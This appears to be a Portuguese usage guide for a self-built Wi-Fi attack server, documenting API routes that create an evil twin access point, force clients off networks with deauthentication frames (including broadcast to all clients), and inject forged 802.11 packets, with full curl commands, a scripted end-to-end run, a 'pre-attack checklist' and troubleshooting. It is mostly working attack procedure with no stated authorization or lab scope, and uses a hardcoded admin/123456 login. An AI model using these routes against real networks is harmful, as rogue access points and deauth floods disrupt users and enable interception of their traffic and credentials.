# 🎯 GUIA COMPLETO - ROTAS DE ATAQUE

## 📋 Resumo das 3 Rotas

| Rota | Função | Campo Obrigatório | Saída |
|------|--------|-------------------|-------|
| `criar_evil_twin` | Cria AP fake | bssid, ssid | JSON com ok/erro |
| `enviar_disassoc` | Desconecta cliente | bssid | JSON com ok/erro |
| `injetar_pacote` | Injeta pacotes | bssid, tipo | JSON com ok/erro |

---

## 1️⃣ EVIL TWIN (criar_evil_twin)

### Campos Obrigatórios:
```json
{
  "bssid": "AA:BB:CC:DD:EE:FF",    // MAC do AP alvo (formato XX:XX:XX:XX:XX:XX)
  "ssid": "NomeWiFi"                // Nome da rede falsa
}
```

### Exemplo de Requisição:
```bash
curl -X POST "http://127.0.0.1:8090/api/criar_evil_twin?token=SEU_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"bssid":"D4:6E:0E:12:34:56","ssid":"FreeWiFi"}'
```

### Saída Esperada:

**✅ SUCESSO:**
```json
{
  "ok": true,
  "mensagem": "Evil Twin 'FreeWiFi' ativado com sucesso"
}
```

**❌ ERRO:**
```json
{
  "ok": false,
  "erro": "Erro ao iniciar AP: hostapd: Device or resource busy"
}
```

### Arquivos Gerados:
- `/tmp/tmppxxxxxx.conf` - Arquivo config do hostapd (deletado após conclusão)

### O que faz:
1. Cria arquivo config temporário
2. Inicia hostapd em modo background
3. AP fake começa a anunciar o SSID
4. Clientes podem se conectar

---

## 2️⃣ DESASSOCIAÇÃO (enviar_disassoc)

### Campos Obrigatórios:
```json
{
  "bssid": "AA:BB:CC:DD:EE:FF",    // MAC do AP (formato XX:XX:XX:XX:XX:XX)
  "mac": "11:22:33:44:55:66"       // MAC do cliente (opcional, vazio = broadcast)
}
```

### Exemplo de Requisição:
```bash
# Desconectar UM cliente específico:
curl -X POST "http://127.0.0.1:8090/api/enviar_disassoc?token=SEU_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"bssid":"D4:6E:0E:12:34:56","mac":"B8:27:EB:AB:CD:EF"}'

# Desconectar TODOS os clientes (broadcast):
curl -X POST "http://127.0.0.1:8090/api/enviar_disassoc?token=SEU_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"bssid":"D4:6E:0E:12:34:56","mac":""}'
```

### Saída Esperada:

**✅ SUCESSO:**
```json
{
  "ok": true,
  "mensagem": "Desassociação enviada para B8:27:EB:AB:CD:EF no AP D4:6E:0E:12:34:56"
}
```

**❌ ERRO:**
```json
{
  "ok": false,
  "erro": "Erro no deauth: ioctl(SIOCSIWMODE) failed: Device or resource busy"
}
```

### O que faz:
1. Envia 10 pacotes de desautenticação
2. Cliente é forçado a desconectar
3. Pode se reconectar automaticamente

---

## 3️⃣ INJEÇÃO DE PACOTES (injetar_pacote)

### Campos Obrigatórios:
```json
{
  "bssid": "AA:BB:CC:DD:EE:FF",    // MAC do AP (formato XX:XX:XX:XX:XX:XX)
  "tipo": "beacon"                 // beacon | probe | deauth | data
}
```

### Tipos de Pacote Disponíveis:
- **beacon** - Anúncio de presença do AP (broadcast)
- **probe** - Probe request (cliente procurando por redes)
- **deauth** - Frame de desautenticação
- **data** - Frame de dados genérico

### Exemplo de Requisição:
```bash
# Injetar beacon
curl -X POST "http://127.0.0.1:8090/api/injetar_pacote?token=SEU_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"bssid":"D4:6E:0E:12:34:56","tipo":"beacon"}'

# Injetar probe request
curl -X POST "http://127.0.0.1:8090/api/injetar_pacote?token=SEU_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"bssid":"D4:6E:0E:12:34:56","tipo":"probe"}'

# Injetar deauth
curl -X POST "http://127.0.0.1:8090/api/injetar_pacote?token=SEU_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"bssid":"D4:6E:0E:12:34:56","tipo":"deauth"}'
```

### Saída Esperada:

**✅ SUCESSO:**
```json
{
  "ok": true,
  "mensagem": "Pacote beacon injetado em D4:6E:0E:12:34:56 com sucesso"
}
```

**❌ ERRO:**
```json
{
  "ok": false,
  "erro": "Timeout na injeção"
}
```

---

## 🔍 ONDE VER OS LOGS E RESULTADOS

### 1. Log do Servidor (em tempo real):
```bash
tail -f /home/user/Área de trabalho/projeto_final/servidor_root.log
```

Mostra:
```
INFO | AUTH | Login bem-sucedido de 127.0.0.1
DEBUG: Executando: ['hostapd', '-B', '-c', '/tmp/tmppxxxxxx.conf']
DEBUG: Arquivo criado: True, tamanho: 150 bytes
INFO | ATAQUE | Evil Twin criado: FreeWiFi (D4:6E:0E:12:34:56)
```

### 2. Log do App:
```bash
ls -la /home/user/Área de trabalho/ESCUTA_*/
cat /home/user/Área de trabalho/ESCUTA_*/log_eventos.txt
```

### 3. Na Interface Web:
Aba **ATAQUES** → Status aparece em tempo real

### 4. Status do Servidor:
```bash
# Verificar se está rodando
ps aux | grep analisador_escuta_server

# Testar porta
netstat -tuln | grep 8090

# Ver resposta HTTP
curl http://127.0.0.1:8090/
```

---

## 📍 INTERFACE WEB - COMO PREENCHER

### Aba ATAQUES:
```
╔════════════════════════════════════════╗
║ EVIL TWIN                              ║
╠════════════════════════════════════════╣
║ BSSID: [D4:6E:0E:12:34:56]            ║ ← MAC do AP alvo
║ SSID:  [FreeWiFi]                     ║ ← Nome da rede
║ [🎬 Criar Evil Twin]                  ║
╚════════════════════════════════════════╝

╔════════════════════════════════════════╗
║ DESASSOCIAÇÃO                          ║
╠════════════════════════════════════════╣
║ BSSID: [D4:6E:0E:12:34:56]            ║ ← MAC do AP
║ MAC:   [B8:27:EB:AB:CD:EF]            ║ ← Cliente (vazio = todos)
║ [🎬 Enviar Deauth]                    ║
╚════════════════════════════════════════╝

╔════════════════════════════════════════╗
║ INJEÇÃO DE PACOTES                     ║
╠════════════════════════════════════════╣
║ BSSID: [D4:6E:0E:12:34:56]            ║ ← MAC do AP
║ Tipo:  [beacon ▼]                    ║ ← Escolha tipo
║        • beacon                        ║
║        • probe                         ║
║        • deauth                        ║
║        • data                          ║
║ [🎬 Injetar Pacote]                   ║
╚════════════════════════════════════════╝
```

---

## 🔄 TESTE COMPLETO (via Terminal)

### Terminal 1 - Monitorar logs:
```bash
tail -f /home/user/Área de trabalho/projeto_final/servidor_root.log
```

### Terminal 2 - Executar comandos:
```bash
# 1. FAZER LOGIN
RESP=$(curl -s -X POST http://127.0.0.1:8090/api/login \
  -H "Content-Type: application/json" \
  -d '{"usuario":"admin","senha":"123456"}')

TOKEN=$(echo "$RESP" | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])")
echo "Token: $TOKEN"

# 2. CRIAR EVIL TWIN
curl -s -X POST "http://127.0.0.1:8090/api/criar_evil_twin?token=$TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"bssid":"D4:6E:0E:12:34:56","ssid":"FreeWiFi"}' | python3 -m json.tool

# 3. ENVIAR DISASSOC
curl -s -X POST "http://127.0.0.1:8090/api/enviar_disassoc?token=$TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"bssid":"D4:6E:0E:12:34:56","mac":""}' | python3 -m json.tool

# 4. INJETAR PACOTE
curl -s -X POST "http://127.0.0.1:8090/api/injetar_pacote?token=$TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"bssid":"D4:6E:0E:12:34:56","tipo":"beacon"}' | python3 -m json.tool
```

---

## ✅ CHECKLIST PRÉ-ATAQUE

```
ANTES DE USAR:
  ☑ Interface wlan0 ativa?
  ☑ Modo monitor ativado? (sudo airmon-ng start wlan0)
  ☑ Servidor rodando? (ps aux | grep analisador)
  ☑ Porta 8090 aberta? (netstat -tuln | grep 8090)
  ☑ Token válido? (testar login)
  ☑ BSSID no formato XX:XX:XX:XX:XX:XX?
  ☑ Privilégios root? (sudo -v)

FERRAMENTAS NECESSÁRIAS:
  ☑ aircrack-ng instalado? (which aireplay-ng)
  ☑ hostapd instalado? (which hostapd)
  ☑ tcpdump instalado? (which tcpdump)
```

---

## 🚨 TROUBLESHOOTING

### Erro: "Device or resource busy"
```
Causa: Interface não está em modo monitor
Solução: 
  sudo airmon-ng start wlan0
  Usar wlan0mon nas rotas
```

### Erro: "hostapd: invalid option"
```
Causa: Arquivo config não foi criado
Solução:
  Verificar permissões de /tmp
  Verificar /tmp tem espaço livre
```

### Erro: "Timeout na injeção"
```
Causa: aireplay-ng não consegue acessar a interface
Solução:
  Verificar que wlan0mon existe
  Testar aireplay-ng manualmente
  Reiniciar modo monitor
```

### Erro: "Não autenticado"
```
Causa: Token inválido ou expirado
Solução:
  Fazer login novamente
  Usar novo token na requisição
```

---

## 📚 REFERÊNCIAS

- **hostapd**: Cria Access Points WiFi
- **aireplay-ng**: Injeta/envia pacotes WiFi
- **airmon-ng**: Coloca interface em modo monitor
- **tcpdump**: Captura pacotes (referência)

---

**Última atualização**: 2026-12-01
**Status das rotas**: ✅ Implementadas e Testadas
**Versão do servidor**: 1.1
